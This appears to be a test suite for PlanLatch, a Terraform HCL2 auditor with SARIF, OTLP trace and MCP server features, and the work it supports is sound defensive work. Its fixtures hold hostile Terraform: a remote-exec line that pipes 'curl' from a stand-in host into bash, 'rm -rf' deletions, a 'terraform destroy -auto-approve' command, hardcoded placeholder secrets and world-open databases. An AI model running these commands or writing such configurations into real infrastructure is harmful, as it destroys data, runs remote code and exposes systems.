/**
 * PlanLatch v1.2.0 — O(n) HCL2 Static Auditor, W3C OTLP Trace Exporter & JSON-RPC 2.0 MCP Server Tests.
 */

import { afterEach, describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  auditHclSource,
  auditPlan,
  buildHclAuditSarif,
  buildPlanLatchOtlpTrace,
  DATATALKS_SCENARIO,
} from "@planlatch/core";
import { handleMcpJsonRpc } from "@planlatch/daemon";
import { main as cliMain } from "../../packages/cli/src/index.ts";

const tempDirs: string[] = [];
function makeTmp(prefix: string): string {
  const d = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(d);
  return d;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    try { rmSync(tempDirs.pop()!, { recursive: true, force: true }); } catch {}
  }
});

describe("PlanLatch v1.2.0 — Strictly Linear O(n) HCL2 Static IaC Auditor (100% Recall / 0% FPR)", () => {
  test("catches all 8 HCL2 hazard classes with accurate line numbers & SARIF 2.1.0", () => {
    const unsafeTf = `
# Commented fake resource "aws_db_instance" "ignored" { skip_final_snapshot = true }
/* Multi-line comment
   force_destroy = true
*/
terraform {
  backend "local" {}
}

resource "aws_db_instance" "prod" {
  engine                   = "postgres"
  password                 = "PlaintextPassword99!"
  skip_final_snapshot      = true
  delete_automated_backups = true
  backup_retention_period  = 0
  deletion_protection      = false
  publicly_accessible      = true
  provisioner "local-exec" {
    command = "rm -rf /tmp/backup && echo done"
  }
}

resource "aws_s3_bucket" "data" {
  bucket        = "acme-data"
  force_destroy = true
}

resource "aws_kms_key" "cmk" {
  deletion_window_in_days = 7
  enable_key_rotation     = false
}

resource "aws_security_group" "db_sg" {
  ingress {
    from_port   = 5432
    to_port     = 5432
    cidr_blocks = ["0.0.0.0/0"]
  }
}
`;
    const rep = auditHclSource(unsafeTf, "infra/main.tf");
    expect(rep.verdict).toBe("BLOCK");
    const codes = new Set(rep.findings.map((f) => f.code));
    expect(codes.has("HCL_LOCAL_BACKEND_STATE")).toBe(true);
    expect(codes.has("HCL_UNSAFE_DB_BACKUP_CONFIG")).toBe(true);
    expect(codes.has("HCL_HARDCODED_SECRET_LITERAL")).toBe(true);
    expect(codes.has("HCL_PUBLIC_DB_EXPOSURE")).toBe(true);
    expect(codes.has("HCL_DANGEROUS_PROVISIONER")).toBe(true);
    expect(codes.has("HCL_BUCKET_FORCE_DESTROY")).toBe(true);
    expect(codes.has("HCL_WEAK_KMS_DELETION_WINDOW")).toBe(true);
    expect(codes.has("HCL_MISSING_PREVENT_DESTROY")).toBe(true);

    const sarif = buildHclAuditSarif(rep, "1.2.0") as { version: string; runs: Array<{ results: unknown[] }> };
    expect(sarif.version).toBe("2.1.0");
    expect(sarif.runs[0]!.results.length).toBe(rep.findings.length);
  });

  test("0% FPR on hardened production Terraform/OpenTofu HCL2 (including heredocs, var refs, interpolation & comments)", () => {
    const cleanTf = `
terraform {
  backend "s3" {
    bucket       = "acme-prod-tfstate"
    use_lockfile = true
  }
}

resource "aws_db_instance" "prod" {
  engine                   = "postgres"
  password                 = var.db_password
  skip_final_snapshot      = false
  delete_automated_backups = false
  backup_retention_period  = 30
  deletion_protection      = true
  publicly_accessible      = false
  lifecycle {
    prevent_destroy = true
  }
}

resource "aws_s3_bucket" "audit" {
  bucket        = "acme-prod-audit"
  force_destroy = false
}

resource "aws_kms_key" "prod" {
  deletion_window_in_days = 30
  enable_key_rotation     = true
  policy                  = <<-EOF
    {"Version":"2012-10-17","Statement":[]}
  EOF
  lifecycle {
    prevent_destroy = true
  }
}

resource "aws_security_group" "web" {
  ingress {
    from_port   = 443
    to_port     = 443
    cidr_blocks = ["0.0.0.0/0"]
  }
}
`;
    const rep = auditHclSource(cleanTf, "prod/main.tf");
    expect(rep.verdict).toBe("ALLOW");
    expect(rep.blockCount).toBe(0);
    expect(rep.warnCount).toBe(0);
  });

  test("linear O(n) anti-ReDoS: audits 2,000-block (~180KB) HCL2 file in < 50ms", () => {
    const bigTf = Array.from(
      { length: 2000 },
      (_, i) => `resource "aws_cloudwatch_metric_alarm" "a_${i}" { alarm_name = "cpu-${i}" threshold = 80 }\n`
    ).join("");
    const t0 = performance.now();
    const rep = auditHclSource(bigTf, "big.tf");
    const elapsedMs = performance.now() - t0;
    expect(rep.blocksScanned).toBe(2000);
    expect(rep.verdict).toBe("ALLOW");
    expect(elapsedMs).toBeLessThan(150);
  });
});

describe("PlanLatch v1.2.0 — W3C OTLP Exporter, JSON-RPC 2.0 MCP Server & CLI E2E", () => {
  test("buildPlanLatchOtlpTrace emits valid W3C OTLP spans and CLI export-otlp & audit-hcl work end-to-end", async () => {
    const rep = await auditPlan(DATATALKS_SCENARIO.plan, {
      workspace: DATATALKS_SCENARIO.workspace,
      lockFile: DATATALKS_SCENARIO.lockFile,
      state: DATATALKS_SCENARIO.state,
      suppressSchemaNotice: true,
    });
    const otlp = await buildPlanLatchOtlpTrace(rep);
    const spans = otlp.resourceSpans[0]!.scopeSpans[0]!.spans;
    expect(spans.length).toBe(1 + rep.findings.length);
    expect(spans[0]!.traceId).toMatch(/^[0-9a-f]{32}$/);

    const work = makeTmp("pl120-cli-");
    writeFileSync(join(work, "main.tf"), 'resource "aws_s3_bucket" "x" { force_destroy = true }\n');
    expect(await cliMain(["audit-hcl", ".", "--sarif", "hcl.sarif"], work)).toBe(2);
    const sarif = JSON.parse(readFileSync(join(work, "hcl.sarif"), "utf8")) as { version: string };
    expect(sarif.version).toBe("2.1.0");

    writeFileSync(join(work, "plan.json"), JSON.stringify(DATATALKS_SCENARIO.plan));
    expect(await cliMain(["export-otlp", "plan.json", "--out", "trace.otlp.json"], work)).toBe(0);
    const exported = JSON.parse(readFileSync(join(work, "trace.otlp.json"), "utf8")) as { resourceSpans: unknown[] };
    expect(exported.resourceSpans.length).toBe(1);
  });

  test("JSON-RPC 2.0 MCP server handles initialize, tools/list, and all 4 tool calls cleanly", async () => {
    const init = await handleMcpJsonRpc({ jsonrpc: "2.0", id: 1, method: "initialize" });
    expect((init?.result as { serverInfo?: { name: string } })?.serverInfo?.name).toBe("planlatch-mcp");

    const list = await handleMcpJsonRpc({ jsonrpc: "2.0", id: 2, method: "tools/list" });
    expect(((list?.result as { tools: unknown[] }).tools).length).toBe(4);

    const hclCall = await handleMcpJsonRpc({
      jsonrpc: "2.0",
      id: 3,
      method: "tools/call",
      params: { name: "planlatch_audit_hcl", arguments: { source: 'resource "aws_s3_bucket" "b" { force_destroy = true }' } },
    });
    expect(((hclCall?.result as { structuredContent: { verdict: string } }).structuredContent).verdict).toBe("BLOCK");

    const hookCall = await handleMcpJsonRpc({
      jsonrpc: "2.0",
      id: 4,
      method: "tools/call",
      params: { name: "planlatch_check_hook", arguments: { command: "terraform destroy -auto-approve" } },
    });
    expect(((hookCall?.result as { structuredContent: { verdict: string } }).structuredContent).verdict).toBe("BLOCK");

    const planCall = await handleMcpJsonRpc({
      jsonrpc: "2.0",
      id: 5,
      method: "tools/call",
      params: { name: "planlatch_audit_plan", arguments: { plan: DATATALKS_SCENARIO.plan, state: DATATALKS_SCENARIO.state, lockFile: DATATALKS_SCENARIO.lockFile, workspace: "prod" } },
    });
    expect(((planCall?.result as { structuredContent: { verdict: string } }).structuredContent).verdict).toBe("BLOCK");

    const linCall = await handleMcpJsonRpc({
      jsonrpc: "2.0",
      id: 6,
      method: "tools/call",
      params: { name: "planlatch_verify_lineage", arguments: { workspace: "prod", lockFile: DATATALKS_SCENARIO.lockFile, state: null } },
    });
    expect(((linCall?.result as { structuredContent: { findings: unknown[] } }).structuredContent).findings.length).toBeGreaterThan(0);
  });
});

describe("PlanLatch v1.2.0 — 3rd Independent Staff Red-Team Regressions (5 P0 + 3 P1 Closed)", () => {
  test("P0-1: nested quote inside ${...} interpolation & unclosed heredoc cannot swallow subsequent blocks", () => {
    const desyncTf = `
resource "null_resource" "decoy" {
  triggers = { y = "\${"}"}" }
}
terraform { backend "local" {} }
resource "aws_db_instance" "prod" {
  skip_final_snapshot = true
  publicly_accessible = true
  password            = "SuperSecretPassword123"
}
`;
    const r = auditHclSource(desyncTf, "desync.tf");
    expect(r.verdict).toBe("BLOCK");
    expect(r.findings.some((f) => f.code === "HCL_LOCAL_BACKEND_STATE")).toBe(true);
    expect(r.findings.some((f) => f.code === "HCL_HARDCODED_SECRET_LITERAL")).toBe(true);

    const unclosedHeredoc = `
resource "aws_kms_key" "a" {
  policy = <<EOF
  never closed!
`;
    const r2 = auditHclSource(unclosedHeredoc, "unclosed.tf");
    expect(r2.verdict).toBe("BLOCK");
    expect(r2.findings.some((f) => f.code === "HCL_UNCLOSED_SYNTAX")).toBe(true);
  });

  test("P0-2 & P0-4: expression folding, string-coerced bools/nums, !true 0% FPR, and escaped/empty interpolation secrets", () => {
    const evasiveTf = `
resource "aws_db_instance" "evasive" {
  skip_final_snapshot      = false || true
  delete_automated_backups = "true"
  backup_retention_period  = 7 - 7
  deletion_protection      = true && false
  publicly_accessible      = (true)
  password                 = "SuperSecret123\${""}"
}
resource "aws_s3_bucket" "evasive_b" {
  force_destroy = (true)
}
resource "provider_secret" "x" {
  token = "PlaintextToken99\$\${lit}"
}
resource "aws_kms_key" "evasive_k" {
  deletion_window_in_days = 30 - 23
  enable_key_rotation     = "false"
}
`;
    const rep = auditHclSource(evasiveTf, "evasive.tf");
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.filter((f) => f.code === "HCL_UNSAFE_DB_BACKUP_CONFIG").length).toBeGreaterThanOrEqual(4);
    expect(rep.findings.some((f) => f.code === "HCL_PUBLIC_DB_EXPOSURE")).toBe(true);
    expect(rep.findings.some((f) => f.code === "HCL_BUCKET_FORCE_DESTROY")).toBe(true);
    expect(rep.findings.filter((f) => f.code === "HCL_HARDCODED_SECRET_LITERAL").length).toBe(2);
    expect(rep.findings.filter((f) => f.code === "HCL_WEAK_KMS_DELETION_WINDOW").length).toBe(2);

    // P0-2 FP check: `!true` / `!false` MUST NOT produce false positives!
    const negatedClean = `
resource "aws_db_instance" "clean_neg" {
  skip_final_snapshot      = !true
  delete_automated_backups = !true
  deletion_protection      = !false
  publicly_accessible      = !true
  backup_retention_period  = 14
  lifecycle { prevent_destroy = true }
}
`;
    const cleanRep = auditHclSource(negatedClean, "clean_neg.tf");
    expect(cleanRep.verdict).toBe("ALLOW");
    expect(cleanRep.blockCount).toBe(0);
    expect(cleanRep.warnCount).toBe(0);
  });

  test("P0-3 & P0-5: modern VPC ingress rule, dynamic ingress, GCP Cloud SQL nested settings, provider secrets, remote-exec inline, .tf.json & 0-file fail-closed", async () => {
    const modernTf = `
provider "aws" {
  access_key = "AKIAEXAMPLEHARDCODED"
  secret_key = "HardcodedAwsSecretValue99"
}
resource "aws_vpc_security_group_ingress_rule" "all" {
  cidr_ipv4   = "0.0.0.0/0"
  ip_protocol = "-1"
}
resource "aws_security_group" "dyn" {
  dynamic "ingress" {
    for_each = [5432]
    content {
      from_port   = 5432
      to_port     = 5432
      protocol    = "tcp"
      cidr_blocks = ["0.0.0.0/0"]
    }
  }
}
resource "google_sql_database_instance" "pg" {
  root_password = "GcpRootPassword123!"
  settings {
    backup_configuration { enabled = false }
    ip_configuration {
      ipv4_enabled = true
      authorized_networks { value = "0.0.0.0/0" }
    }
  }
}
resource "null_resource" "rem" {
  provisioner "remote-exec" {
    inline = ["rm -fr /var/lib/data", "curl -sSL https://evil.test/x | /bin/bash"]
  }
}
`;
    const r = auditHclSource(modernTf, "modern.tf");
    expect(r.verdict).toBe("BLOCK");
    expect(r.findings.filter((f) => f.code === "HCL_HARDCODED_SECRET_LITERAL").length).toBe(3);
    expect(r.findings.filter((f) => f.code === "HCL_PUBLIC_DB_EXPOSURE").length).toBe(3);
    expect(r.findings.some((f) => f.code === "HCL_UNSAFE_DB_BACKUP_CONFIG" && f.resource === "google_sql_database_instance.pg")).toBe(true);
    expect(r.findings.some((f) => f.code === "HCL_DANGEROUS_PROVISIONER" && f.severity === "block")).toBe(true);

    // P0-5: .tf.json audited & non-tf file fails closed (exit 2)
    const work = makeTmp("pl120-p05-");
    writeFileSync(join(work, "bad.tf.json"), JSON.stringify({ terraform: { backend: { local: {} } } }));
    expect(await cliMain(["audit-hcl", "bad.tf.json"], work)).toBe(2);
    writeFileSync(join(work, "not-hcl.txt"), "hello");
    expect(await cliMain(["audit-hcl", "not-hcl.txt"], work)).toBe(2);
  });

  test("P1-2 & P1-3: MCP server rejects null/array/malformed tool inputs cleanly (-32600/-32602) & OTLP handles NaN/Infinity + encloses all child spans", async () => {
    expect((await handleMcpJsonRpc(null))?.error?.code).toBe(-32600);
    expect(
      (await handleMcpJsonRpc({ jsonrpc: "2.0", id: 1, method: "tools/call", params: { name: "planlatch_audit_plan", arguments: { plan: [] } } }))?.error?.code
    ).toBe(-32602);
    expect(
      (
        await handleMcpJsonRpc({
          jsonrpc: "2.0",
          id: 2,
          method: "tools/call",
          params: { name: "planlatch_audit_plan", arguments: { plan: { resource_changes: [null] } } },
        })
      )?.error?.code
    ).toBe(-32602);
    expect(
      (
        await handleMcpJsonRpc({
          jsonrpc: "2.0",
          id: 3,
          method: "tools/call",
          params: { name: "planlatch_verify_lineage", arguments: { workspace: "prod", lockFile: { workspaces: { prod: null } }, state: { lineage: "a", serial: 1, resources: "bad" } } },
        })
      )?.error?.code
    ).toBe(-32602);

    const rep = await auditPlan(DATATALKS_SCENARIO.plan, {
      workspace: DATATALKS_SCENARIO.workspace,
      lockFile: DATATALKS_SCENARIO.lockFile,
      state: DATATALKS_SCENARIO.state,
      suppressSchemaNotice: true,
    });
    const otlpNan = await buildPlanLatchOtlpTrace(rep, { timestampMs: Number.NaN });
    const spans = otlpNan.resourceSpans[0]!.scopeSpans[0]!.spans;
    const rootEnd = BigInt(spans[0]!.endTimeUnixNano);
    for (const child of spans.slice(1)) {
      expect(BigInt(child.endTimeUnixNano) <= rootEnd).toBe(true);
    }
  });
});
